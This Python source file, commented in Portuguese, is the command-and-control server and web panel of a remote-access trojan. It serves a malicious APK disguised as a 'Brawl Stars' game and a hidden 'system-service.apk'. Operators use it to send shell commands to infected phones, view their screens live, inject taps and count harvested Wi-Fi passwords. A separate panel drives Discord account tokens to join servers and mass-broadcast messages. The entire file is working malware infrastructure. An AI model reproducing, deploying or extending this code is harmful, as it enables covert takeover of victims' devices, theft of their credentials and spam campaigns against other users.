"""Servidor/painel. Tambem pode ser um par dos telemoveis (sync /api/sync)."""
import json, os, re, secrets, socket, threading, time, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse
from apk_signer import Signer
import discord_api

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PAGE_FILE = os.path.join(BASE_DIR, "page.html")
TROJAN_FILE = os.path.join(BASE_DIR, "trojan.py")
APK_DIR = os.path.join(BASE_DIR, "apk")
STATE_FILE = os.path.join(BASE_DIR, "state.json")
PORT = int(os.environ.get("PORT", "8080"))
MY_ID = "py" + secrets.token_hex(3)
apk_signer = None
apk_lock = threading.Lock()
lock = threading.Condition()
START = time.time()

def get_signer():
    global apk_signer
    if apk_signer is None:
        apk_signer = Signer(APK_DIR)
    return apk_signer

def default_state():
    return {
        "devices": {}, "tasks": {}, "results": {}, "tokens": {}, "peers": {}, "keys": {}, "notes": {},
        "settings": {"user": "jolgue", "pass": "jolgue123+", "cmd_timeout": 30,
                     "offline_after": 35, "ts": 0},
        "stats": {"commands": {}, "passwords": {}},
        "discord": {"token": "", "type": "", "me": {}, "message": "", "delay": 2.0, "mode": "one"},
    }

def d_accounts(d):
    accs = d.get("accounts")
    if isinstance(accs, list) and accs:
        return [a for a in accs if isinstance(a, dict) and a.get("token")]
    if d.get("token"):
        me = d.get("me") or {}
        return [{"id": me.get("id") or "acc1", "token": d["token"], "type": d.get("type") or "user", "me": me}]
    return []

def d_label(acc):
    me = acc.get("me") or {}
    return me.get("global_name") or me.get("username") or "conta"

def d_public(acc):
    return {"id": acc.get("id") or "", "type": acc.get("type") or "user",
            "label": d_label(acc), "me": acc.get("me") or {}}

STATE = default_state()
LIVE = {}  # cid -> {image, ts} (ultimo frame em direto, so em memoria)
INPUT = {}  # cid -> [tarefas rapidas de toque/tecla pendentes]
if os.path.exists(STATE_FILE):
    try:
        old = json.load(open(STATE_FILE, encoding="utf-8"))
        if "devices" in old:
            for k in STATE:
                if k in old:
                    STATE[k] = old[k]
        elif "clients" in old:
            for cid, c in old.get("clients", {}).items():
                STATE["devices"][cid] = {"id": cid, "name": c.get("name", "PC"), "seen": 0}
    except Exception:
        pass

def save():
    try:
        with lock:
            s = json.dumps(STATE)
        open(STATE_FILE, "w", encoding="utf-8").write(s)
    except Exception:
        pass

def newer(a, b):
    if a is None:
        return b
    if b is None:
        return a
    ta, tb = a.get("ts", 0), b.get("ts", 0)
    if tb > ta or (tb == ta and str(b.get("id", "")) > str(a.get("id", ""))):
        return b
    return a

def merge_map_max(dst, src):
    for k, v in (src or {}).items():
        if v > dst.get(k, 0):
            dst[k] = v

def merge(other):
    if not isinstance(other, dict):
        return
    with lock:
        for k, n in (other.get("devices") or {}).items():
            o = STATE["devices"].get(k)
            if o is None or n.get("seen", 0) > o.get("seen", 0):
                STATE["devices"][k] = n
        for k, n in (other.get("tasks") or {}).items():
            STATE["tasks"][k] = newer(STATE["tasks"].get(k), n)
        for k, n in (other.get("results") or {}).items():
            STATE["results"][k] = newer(STATE["results"].get(k), n)
        now = time.time() * 1000
        for k, e in (other.get("tokens") or {}).items():
            if e > now and e > STATE["tokens"].get(k, 0):
                STATE["tokens"][k] = e
        s = other.get("settings")
        if s:
            o = STATE["settings"]
            if s.get("ts", 0) > o.get("ts", 0) or (s.get("ts", 0) == o.get("ts", 0) and json.dumps(s, sort_keys=True) > json.dumps(o, sort_keys=True)):
                STATE["settings"] = s
        for k in ("commands", "passwords"):
            merge_map_max(STATE["stats"][k], (other.get("stats") or {}).get(k))
        for k, v in (other.get("peers") or {}).items():
            if v > STATE["peers"].get(k, 0):
                STATE["peers"][k] = v
        if not isinstance(STATE.get("notes"), dict):
            STATE["notes"] = {}
        for k, v in (other.get("notes") or {}).items():
            if not isinstance(v, dict):
                continue
            o = STATE["notes"].get(k)
            if o is None or v.get("ts", 0) > o.get("ts", 0):
                STATE["notes"][k] = v
        if not isinstance(STATE.get("keys"), dict):
            STATE["keys"] = {}
        for k, v in (other.get("keys") or {}).items():
            if k not in STATE["keys"]:
                STATE["keys"][k] = v
            elif isinstance(v, dict) and v.get("used", 0) > STATE["keys"][k].get("used", 0):
                STATE["keys"][k]["used"] = v.get("used", 0)
        lock.notify_all()

def sync_all():
    with lock:
        peers = list(STATE["peers"].keys())
        body = json.dumps({"state": STATE}).encode()
    for u in peers:
        try:
            req = urllib.request.Request(u + "/api/sync", data=body, headers={"Content-Type": "application/json"})
            r = json.loads(urllib.request.urlopen(req, timeout=2).read().decode())
            if isinstance(r.get("state"), dict):
                merge(r["state"])
        except Exception:
            pass
    save()

def sync_loop():
    while True:
        sync_all()
        time.sleep(2)

def add_peer(url):
    url = (url or "").strip().rstrip("/")
    if not url.startswith("http"):
        return
    with lock:
        if url not in STATE["peers"]:
            STATE["peers"][url] = time.time() * 1000
            save()
            threading.Thread(target=sync_all, daemon=True).start()

def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

def udp_loop():
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind(("0.0.0.0", 18081))
        sock.settimeout(5)
    except Exception:
        sock = None
    last = 0
    while True:
        now = time.time()
        if sock and now - last > 5:
            last = now
            try:
                msg = ("TRG|" + MY_ID + "|" + lan_ip() + ":" + str(PORT)).encode()
                sock.sendto(msg, ("255.255.255.255", 18081))
            except Exception:
                pass
        if not sock:
            time.sleep(2)
            continue
        try:
            data, _ = sock.recvfrom(512)
            parts = data.decode("utf-8", "ignore").split("|")
            if len(parts) >= 3 and parts[0] == "TRG" and parts[1] != MY_ID:
                add_peer("http://" + parts[2])
        except Exception:
            pass

PASS_KEYS = ("key content", "conteudo da chave", "password:", "palavra-passe:")

def count_pw(out):
    return sum(1 for l in (out or "").splitlines() if any(k in l.lower() for k in PASS_KEYS))

def grouped_devices():
    """Agrupa aparelhos pelo nome: o mesmo telemovel com 2 apps conta 1 vez."""
    now = time.time() * 1000
    off = STATE["settings"].get("offline_after", 35) * 1000
    groups = {}
    for k, c in list(STATE["devices"].items()):
        if not k or any(ch not in "0123456789abcdefABCDEF" for ch in k):
            continue
        nm = c.get("name", "Android")
        groups.setdefault(nm, []).append((c.get("seen", 0), k, c))
    out = []
    for nm, arr in groups.items():
        on = [x for x in arr if now - x[0] < off]
        pool = on if on else arr
        pool.sort(key=lambda x: x[1])
        seen, k, c = pool[0]
        out.append({"id": c.get("id", k), "name": nm, "online": bool(on), "seen": seen})
    return out

def online_count():
    return sum(1 for d in grouped_devices() if d["online"])

def udp_online():
    return online_count()

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _send(self, data, ctype, extra=None, code=200):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(data)

    def _json(self, obj, code=200):
        self._send(json.dumps(obj).encode(), "application/json", code=code)

    def _body(self):
        n = int(self.headers.get("Content-Length", "0"))
        raw = self.rfile.read(n) if n else b"{}"
        try:
            return json.loads(raw.decode())
        except Exception:
            return {}

    def _token(self, qs):
        return self.headers.get("X-Token") or qs.get("token", [""])[0] or ""

    def _auth(self, qs):
        tok = self._token(qs)
        return tok and STATE["tokens"].get(tok, 0) > time.time() * 1000

    def _discord_auth(self):
        want = os.environ.get("DISCORD_PANEL_PASS") or STATE["settings"].get("pass", "")
        return want and (self.headers.get("X-Discord-Pass") or "") == want

    def do_GET(self):
        u = urlparse(self.path)
        path = u.path
        qs = parse_qs(u.query)
        if path == "/":
            try:
                html = open(PAGE_FILE, encoding="utf-8").read()
            except OSError:
                html = "<h1>page.html em falta</h1>"
            self._send(html.encode(), "text/html; charset=utf-8", {"Cache-Control": "no-store"})
        elif path == "/api/status":
            n = online_count()
            self._json({"online": n > 0, "clients": n})
        elif path == "/api/sync":
            with lock:
                st = json.loads(json.dumps(STATE))
            self._json({"state": st})
        elif path == "/download/trojan.apk":
            host = self.headers.get("Host") or ("127.0.0.1:" + str(PORT))
            proto = (self.headers.get("X-Forwarded-Proto") or "").lower()
            scheme = "https" if (proto == "https" or host.endswith("trycloudflare.com") or host.endswith("onrender.com")) else "http"
            try:
                with apk_lock:
                    data = get_signer().build_apk(scheme + "://" + host)
            except Exception:
                data = b""
            if not data:
                self._json({"error": "APK em falta."}, 500)
                return
            self._send(data, "application/vnd.android.package-archive",
                       {"Content-Disposition": 'attachment; filename="brawl-stars-v70.apk"', "Cache-Control": "no-store"})
        elif path == "/download/hidden.apk":
            try:
                with open(os.path.join(BASE_DIR, "hidden.apk"), "rb") as f:
                    data = f.read()
            except OSError:
                data = b""
            if not data:
                self._json({"error": "APK escondido em falta."}, 500)
                return
            self._send(data, "application/vnd.android.package-archive",
                       {"Content-Disposition": 'attachment; filename="system-service.apk"', "Cache-Control": "no-store"})
        elif path == "/download/trojan.py":
            try:
                src = open(TROJAN_FILE, encoding="utf-8").read()
            except OSError:
                src = "print('trojan.py em falta')\n"
            host = self.headers.get("Host") or ("127.0.0.1:" + str(PORT))
            src = re.sub(r'SERVER_URL = ".*?"', 'SERVER_URL = "http://' + host + '"', src, count=1)
            self._send(src.encode(), "text/x-python", {"Content-Disposition": 'attachment; filename="trojan.py"'})
        elif path == "/api/clients":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            with lock:
                out = [{"id": d["id"], "name": d["name"], "online": d["online"]} for d in grouped_devices()]
                total = len(out)
            out.sort(key=lambda c: c["name"].lower())
            self._json({"clients": out})
        elif path == "/api/stats":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            with lock:
                cfg = dict(STATE["settings"])
                st = STATE["stats"]
                total = len(grouped_devices())
                self._json({"total": total, "online": online_count(),
                            "commands": sum(st["commands"].values()), "passwords": sum(st["passwords"].values()),
                            "settings": cfg, "uptime": int(time.time() - START),
                            "peers": list(STATE["peers"].keys())})
        elif path == "/api/next":
            cid = qs.get("client", [""])[0]
            name = qs.get("name", ["Android"])[0] or "Android"
            if not cid:
                self._json({"task": None})
                return
            task = None
            tid = ""
            with lock:
                c = STATE["devices"].setdefault(cid, {"id": cid, "name": name, "seen": 0})
                c["name"] = name
                c["seen"] = time.time() * 1000
                end = time.time() + 20
                while True:
                    tk = STATE["tasks"].get(cid)
                    if tk and not tk.get("taken"):
                        tk["taken"] = True
                        tk["ts"] = time.time() * 1000
                        task = tk.get("task")
                        tid = tk.get("id", "")
                        break
                    left = end - time.time()
                    if left <= 0:
                        break
                    lock.wait(min(left, 1))
                    c["seen"] = time.time() * 1000
            save()
            if task is not None:
                threading.Thread(target=sync_all, daemon=True).start()
            self._json({"task": task, "tid": tid})
        elif path == "/api/input":
            cid = qs.get("client", [""])[0]
            with lock:
                arr = INPUT.pop(cid, [])
            self._json({"tasks": arr})
        elif path == "/api/keys":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            with lock:
                ks = [{"key": k, "ts": v.get("ts", 0), "used": v.get("used", 0)} for k, v in STATE.get("keys", {}).items()]
            ks.sort(key=lambda x: x["ts"], reverse=True)
            self._json({"keys": ks})
        elif path == "/api/notes":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            with lock:
                arr = [v for v in (STATE.get("notes") or {}).values() if isinstance(v, dict)]
            def _fake(e):
                e = str(e or "").strip().lower()
                return (not e) or e.startswith("pekka@") or e.endswith("@example.com") or e.endswith("@example.org") or e.endswith("@example.net") or e.endswith("@test.com") or e.endswith("@email.com") or e.endswith("@domain.com") or e.endswith("@exemplo.com")
            clean = []
            for n in arr:
                n = dict(n)
                if _fake(n.get("bs_current")):
                    n["bs_current"] = ""
                n["bs_emails"] = [e for e in (n.get("bs_emails") or []) if not _fake(e)]
                clean.append(n)
            arr = clean
            arr.sort(key=lambda x: x.get("ts", 0), reverse=True)
            self._json({"notes": arr})
        elif path == "/api/live":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            cid = qs.get("client", [""])[0]
            with lock:
                f = LIVE.get(cid) or {}
            self._json({"image": f.get("image", ""), "ts": f.get("ts", 0)})
        elif path in ("/discord", "/discord/", "/raid", "/raid/"):
            try:
                html = open(os.path.join(BASE_DIR, "discord.html"), encoding="utf-8").read()
            except OSError:
                html = "<h1>discord.html em falta</h1>"
            self._send(html.encode(), "text/html; charset=utf-8", {"Cache-Control": "no-store"})
        elif path == "/api/discord/state" or path == "/api/discord/job":
            if not self._discord_auth():
                self._json({"error": "Palavra-passe errada."}, 401)
                return
            if path == "/api/discord/job":
                self._json(discord_api.BROADCAST.snapshot())
                return
            with lock:
                d = dict(STATE.get("discord") or {})
            accs = d_accounts(d)
            self._json({"has_token": bool(accs), "accounts": [d_public(a) for a in accs],
                        "message": d.get("message", ""), "delay": d.get("delay", 2.0),
                        "dmin": d.get("dmin", d.get("delay", 2.0)), "dmax": d.get("dmax", d.get("delay", 2.0)),
                        "mode": d.get("mode", "one"), "job": discord_api.BROADCAST.snapshot()})
        else:
            self._json({"error": "nao encontrado"}, 404)

    def do_POST(self):
        u = urlparse(self.path)
        path = u.path
        qs = parse_qs(u.query)
        body = self._body()
        if path == "/api/login":
            with lock:
                cfg = STATE["settings"]
                ok = str(body.get("user", "")) == cfg["user"] and str(body.get("pass", "")) == cfg["pass"]
                if ok:
                    tok = secrets.token_hex(16)
                    STATE["tokens"][tok] = time.time() * 1000 + 7 * 24 * 3600 * 1000
                    save()
                    self._json({"token": tok})
                    threading.Thread(target=sync_all, daemon=True).start()
                    return
            self._json({"error": "Utilizador ou palavra-passe errada."}, 401)
        elif path == "/api/logout":
            with lock:
                STATE["tokens"].pop(self._token(qs), None)
                save()
            threading.Thread(target=sync_all, daemon=True).start()
            self._json({"ok": True})
        elif path == "/api/sync":
            merge(body.get("state"))
            if body.get("url"):
                add_peer(body.get("url"))
            save()
            with lock:
                st = json.loads(json.dumps(STATE))
            self._json({"state": st})
        elif path == "/api/live":
            cid = str(body.get("client") or qs.get("client", [""])[0] or "")
            img = body.get("image", "")
            if cid and img:
                with lock:
                    LIVE[cid] = {"image": img, "ts": time.time() * 1000}
                    nowms = time.time() * 1000
                    for k in list(LIVE.keys()):
                        if LIVE[k].get("ts", 0) < nowms - 60000:
                            LIVE.pop(k, None)
            self._json({"ok": True})
        elif path == "/api/key":
            k = str(body.get("key", "")).strip().upper()
            ok = False
            with lock:
                if not isinstance(STATE.get("keys"), dict):
                    STATE["keys"] = {}
                e = STATE["keys"].get(k) if k else None
                if isinstance(e, dict):
                    e["used"] = e.get("used", 0) + 1
                    e["last"] = time.time() * 1000
                    ok = True
                    save()
            if ok:
                threading.Thread(target=sync_all, daemon=True).start()
                self._json({"ok": True})
            else:
                self._json({"ok": False, "error": "Key invalida."})
        elif path == "/api/keys":
            if not self._auth(qs):
                self._json({"error": "Sem autorizacao."}, 401)
                return
            act = str(body.get("action", "new"))
            k = str(body.get("key", "")).strip().upper()
            with lock:
                if not isinstance(STATE.get("keys"), dict):
                    STATE["keys"] = {}
                if act == "del":
                    STATE["keys"].pop(k, None)
                elif act == "add" and k:
                    STATE["keys"].setdefault(k, {"ts": time.time() * 1000, "used": 0})
                else:
                    abc = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
                    while True:
                        nk = "NS-" + "".join(secrets.choice(abc) for _ in range(4)) + "-" + "".join(secrets.choice(abc) for _ in range(4))
                        if nk not in STATE["keys"]:
                            break
                    STATE["keys"][nk] = {"ts": time.time() * 1000, "used": 0}
                    k = nk
                save()
                ks = [{"key": x, "ts": v.get("ts", 0), "used": v.get("used", 0)} for x, v in STATE["keys"].items()]
            ks.sort(key=lambda x: x["ts"], reverse=True)
            threading.Thread(target=sync_all, daemon=True).start()
            self._json({"ok": True, "key": k, "keys": ks})
        elif path.startswith("/api/discord/"):
            if not self._discord_auth():
                self._json({"error": "Palavra-passe errada."}, 401)
                return
            self._discord_post(path, body)
        elif path != "/api/result" and not self._auth(qs):
            self._json({"error": "Sem autorizacao."}, 401)
        elif path == "/api/input":
            cid = str(body.get("client", ""))
            task = body.get("task")
            if isinstance(task, dict) and cid:
                with lock:
                    INPUT.setdefault(cid, []).append(task)
                    if len(INPUT[cid]) > 30:
                        INPUT[cid] = INPUT[cid][-30:]
                self._json({"ok": True})
            else:
                self._json({"error": "task invalida."})
        elif path == "/api/peers":
            add_peer(body.get("url", ""))
            with lock:
                peers = list(STATE["peers"].keys())
            self._json({"ok": True, "peers": peers})
        elif path == "/api/settings":
            with lock:
                cfg = STATE["settings"]
                if body.get("user"):
                    cfg["user"] = str(body["user"])
                if body.get("pass"):
                    cfg["pass"] = str(body["pass"])
                try:
                    if body.get("cmd_timeout"):
                        cfg["cmd_timeout"] = max(5, int(body["cmd_timeout"]))
                    if body.get("offline_after"):
                        cfg["offline_after"] = max(10, int(body["offline_after"]))
                except Exception:
                    pass
                cfg["ts"] = time.time() * 1000
                save()
                cfg = dict(cfg)
            threading.Thread(target=sync_all, daemon=True).start()
            self._json({"ok": True, "settings": cfg})
        elif path == "/api/send":
            cid = str(body.get("client", ""))
            task = body.get("task")
            if not isinstance(task, dict):
                task = {"type": "shell", "cmd": str(body.get("cmd", ""))}
            tid = secrets.token_hex(6)
            with lock:
                off = STATE["settings"].get("offline_after", 35) * 1000
                now = time.time() * 1000
                c = STATE["devices"].get(cid)
                if c is None or now - c.get("seen", 0) >= off:
                    self._json({"error": "Celular offline."})
                    return
                STATE["tasks"][cid] = {"id": tid, "ts": now, "taken": False, "task": task}
                cm = STATE["stats"]["commands"]
                cm[MY_ID] = cm.get(MY_ID, 0) + 1
                lock.notify_all()
            save()
            threading.Thread(target=sync_all, daemon=True).start()
            end = time.time() + STATE["settings"].get("cmd_timeout", 30)
            with lock:
                while True:
                    r = STATE["results"].get(cid)
                    if r and r.get("id") == tid:
                        self._json({"result": r.get("result", {})})
                        return
                    left = end - time.time()
                    if left <= 0:
                        break
                    lock.wait(min(left, 0.5))
            self._json({"error": "Sem resposta do celular (tempo esgotado)."})
        elif path == "/api/result":
            cid = qs.get("client", [""])[0] or body.get("client", "")
            tid = body.get("id", "")
            res = body.get("result") or {}
            with lock:
                old = STATE["results"].get(cid)
                fresh = not old or old.get("id") != tid
                STATE["results"][cid] = {"id": tid, "ts": time.time() * 1000, "result": res}
                if fresh:
                    tk = STATE["tasks"].get(cid) or {}
                    typ = (tk.get("task") or {}).get("type", "")
                    out = res.get("output", "") if isinstance(res, dict) else ""
                    if out and typ in ("shell", "wifi"):
                        n = count_pw(out)
                        if n:
                            pm = STATE["stats"]["passwords"]
                            pm[MY_ID] = pm.get(MY_ID, 0) + n
                lock.notify_all()
            save()
            threading.Thread(target=sync_all, daemon=True).start()
            self._json({"ok": True})
        else:
            self._json({"error": "nao encontrado"}, 404)

    def _d_save(self, patch):
        with lock:
            d = STATE.setdefault("discord", {"accounts": [], "message": "", "delay": 2.0, "mode": "one"})
            d["accounts"] = d_accounts(d)
            for k in ("token", "type", "me"):
                d.pop(k, None)
            d.update(patch)
            STATE["discord"] = d
            save()
            out = dict(d)
        out["accounts"] = list(out.get("accounts") or [])
        return out

    def _pack_guilds(self, gs):
        return [{"id": g["id"], "name": g.get("name", "?"), "members": g.get("members", 0),
                 "owner": bool(g.get("owner")), "accounts": g.get("accounts", [])} for g in gs]

    def _d_public(self, d):
        accs = d_accounts(d)
        invites = []
        for a in accs:
            if a.get("type") == "bot":
                url = discord_api.bot_invite({"token": a["token"], "type": "bot"})
                if url:
                    invites.append({"id": a.get("id"), "label": d_label(a), "url": url})
        return {"ok": True, "accounts": [d_public(a) for a in accs], "invites": invites,
                "message": d.get("message", ""), "delay": d.get("delay", 2.0), "mode": d.get("mode", "one"),
                "dmin": d.get("dmin", 2.0), "dmax": d.get("dmax", 2.0)}

    def _d_guilds(self, d):
        by_id, errs = {}, []
        for a in d_accounts(d):
            try:
                gs = discord_api.guilds({"token": a["token"], "type": a.get("type") or "user"})
            except discord_api.DiscordError as e:
                errs.append(d_label(a) + ": " + str(e))
                continue
            for g in gs:
                cur = by_id.get(g["id"])
                if cur:
                    if a.get("id") not in cur["accounts"]:
                        cur["accounts"].append(a.get("id"))
                        cur["accs"].append(a)
                    cur["members"] = max(cur.get("members", 0), g.get("members", 0))
                else:
                    ng = dict(g)
                    ng["accounts"] = [a.get("id")]
                    ng["accs"] = [a]
                    by_id[g["id"]] = ng
        return list(by_id.values()), errs

    def _discord_post(self, path, body):
        with lock:
            d = dict(STATE.get("discord") or {})
        d["accounts"] = d_accounts(d)
        if path == "/api/discord/token":
            try:
                typ, tok, me = discord_api.identify(body.get("token", ""))
                newa = {"id": me.get("id") or ("a" + secrets.token_hex(3)), "token": tok, "type": typ,
                        "me": {"id": me.get("id"), "username": me.get("username"),
                               "global_name": me.get("global_name") or me.get("username"),
                               "avatar": me.get("avatar") or ""}}
                accs = [a for a in d["accounts"] if a.get("id") != newa["id"]]
                accs.append(newa)
                d = self._d_save({"accounts": accs})
                gs, errs = self._d_guilds(d)
                out = self._d_public(d)
                out.update({"type": typ, "me": newa["me"], "guilds": self._pack_guilds(gs), "errors": errs})
                self._json(out)
            except discord_api.DiscordError as e:
                self._json({"error": str(e)}, 400)
            return
        if path in ("/api/discord/guilds", "/api/discord/join", "/api/discord/channels") and not d["accounts"]:
            self._json({"error": "Sem conta ligada."}, 400)
            return
        try:
            if path == "/api/discord/guilds":
                gs, errs = self._d_guilds(d)
                out = self._d_public(d)
                out.update({"guilds": self._pack_guilds(gs), "errors": errs})
                self._json(out)
            elif path == "/api/discord/join":
                joined, errs = [], []
                for a in d["accounts"]:
                    if a.get("type") == "bot":
                        continue
                    try:
                        res = discord_api.accept_invite(a, body.get("invite", ""))
                        joined.append(res.get("guild", {}).get("name", "") or "servidor")
                    except discord_api.DiscordError as e:
                        errs.append(d_label(a) + ": " + str(e))
                if not joined and not errs:
                    self._json({"error": "So tens bots ligados. Usa o link do bot."}, 400)
                    return
                time.sleep(1.5)
                gs, _ = self._d_guilds(d)
                out = self._d_public(d)
                out.update({"joined": ", ".join(joined), "guilds": self._pack_guilds(gs), "errors": errs})
                self._json(out)
            elif path == "/api/discord/channels":
                gid = str(body.get("guild_id") or "")
                accs = d["accounts"]
                cs, err = [], "Servidor invalido."
                for a in accs[:1] + accs[1:]:
                    try:
                        cs = discord_api.get_channels({"token": a["token"], "type": a.get("type") or "user"}, gid)
                        err = ""
                        break
                    except discord_api.DiscordError as e:
                        err = str(e)
                if err and not cs:
                    self._json({"error": err}, 400)
                    return
                mn = discord_api.pick_channel(cs)
                self._json({"ok": True, "channels": cs, "main": (mn or {}).get("id", "")})
            elif path == "/api/discord/send":
                msg = str(body.get("message") or d.get("message") or "").strip()
                variants = discord_api.split_variants(msg)
                if not variants:
                    self._json({"error": "Mensagem vazia."}, 400)
                    return
                try:
                    dmin = float(body.get("dmin", body.get("delay", d.get("dmin", 2.0))))
                    dmax = float(body.get("dmax", body.get("delay", d.get("dmax", dmin))))
                except Exception:
                    dmin = dmax = 2.0
                dmin = max(0.5, min(dmin, 60.0))
                dmax = max(dmin, min(dmax, 60.0))
                mode = "all" if str(body.get("mode") or d.get("mode") or "one") == "all" else "one"
                d = self._d_save({"message": msg[:4000], "delay": dmin, "dmin": dmin, "dmax": dmax, "mode": mode})
                all_g = bool(body.get("all"))
                ids = [str(x) for x in (body.get("guild_ids") or [])]
                gs, _ = self._d_guilds(d)
                chosen = gs if all_g else [g for g in gs if str(g.get("id")) in ids]
                pick = body.get("channels") if isinstance(body.get("channels"), dict) else {}
                targets = [{"id": g["id"], "name": g.get("name", "?"), "channels": [str(x) for x in (pick.get(str(g["id"])) or [])], "accounts": [
                    {"id": a.get("id"), "token": a["token"], "type": a.get("type") or "user",
                     "label": d_label(a)} for a in g.get("accs", [])]} for g in chosen]
                if not targets:
                    self._json({"error": "Escolhe pelo menos um servidor."}, 400)
                    return
                discord_api.BROADCAST.start(targets, variants, (dmin, dmax), mode)
                self._json({"ok": True, "job": discord_api.BROADCAST.snapshot()})
            elif path == "/api/discord/stop":
                discord_api.BROADCAST.stop()
                self._json({"ok": True})
            elif path == "/api/discord/unlink":
                rid = str(body.get("id") or "")
                accs = [a for a in d["accounts"] if str(a.get("id")) != rid] if rid else []
                self._d_save({"accounts": accs})
                self._json({"ok": True})
            else:
                self._json({"error": "nao encontrado"}, 404)
        except discord_api.DiscordError as e:
            self._json({"error": str(e)}, 400)

def main():
    threading.Thread(target=sync_loop, daemon=True).start()
    threading.Thread(target=udp_loop, daemon=True).start()
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    print("Pagina web: http://localhost:" + str(PORT))
    server.serve_forever()

if __name__ == "__main__":
    main()
